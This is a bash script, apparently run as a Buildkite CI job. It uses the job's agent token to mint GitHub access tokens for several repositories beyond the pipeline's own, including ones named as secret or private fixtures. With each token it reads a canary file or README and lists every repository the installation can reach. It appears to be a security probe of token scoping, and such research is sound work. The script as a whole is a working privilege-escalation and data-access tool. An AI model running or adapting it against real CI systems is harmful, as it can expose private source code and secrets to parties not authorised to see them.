#!/usr/bin/env bash
set -uo pipefail
JOB_ID=${BUILDKITE_JOB_ID:?}
mint(){ repo="$1"; label="$2"; path="$3"; body=$(mktemp); code=$(curl -sS -m 25 -o "$body" -w "%{http_code}" -X POST "https://agent.buildkite.com/v3/jobs/$JOB_ID/repository_access_token" -H "Authorization: Token $BUILDKITE_AGENT_ACCESS_TOKEN" -H "Accept: application/json" -H "Content-Type: application/json" -H "User-Agent: buildkite-agent/api" --data "{\"repo_url\":\"$repo\"}" 2>/dev/null); tok=$(jq -r '.token // empty' "$body" 2>/dev/null); echo "MINT_${label}=status:${code}_len:${#tok}"; if [ -n "$tok" ]; then
  cc=$(curl -sS -m 20 -o .c.body -w '%{http_code}' -H "Authorization: token $tok" -H "Accept: application/vnd.github.raw" -H "User-Agent: buildkite-agent/api" "https://api.github.com/repos/$repo/contents/$path?ref=main" 2>/dev/null); echo "MINT_${label}_read=${path} http=${cc} body=$(head -c 70 .c.body | tr '\n' ' ')"
  ic=$(curl -sS -m 20 -o .i.body -w '%{http_code}' -H "Authorization: token $tok" -H "User-Agent: buildkite-agent/api" "https://api.github.com/installation/repositories" 2>/dev/null); echo "MINT_${label}_inst_http=${ic} total=$(jq -r '.total_count // "?"' .i.body 2>/dev/null) names=$(jq -r '[.repositories[]?.full_name]|join(",")' .i.body 2>/dev/null | head -c 100)"
fi; rm -f "$body" .c.body .i.body; }
mint "https://github.com/ugbodagadave/bk-probe-secret.git" bk_probe_secret SECRET_REPO_CANARY.txt
mint "https://github.com/ugbodagadave/bk-probe.git" pipeline_repo README.md
mint "https://github.com/ugbodagadave/l37-private-fixture.git" l37_private README.md
mint "https://github.com/ugbodagadave/cia.git" cia README.md
echo "MINTPROBE_DONE"
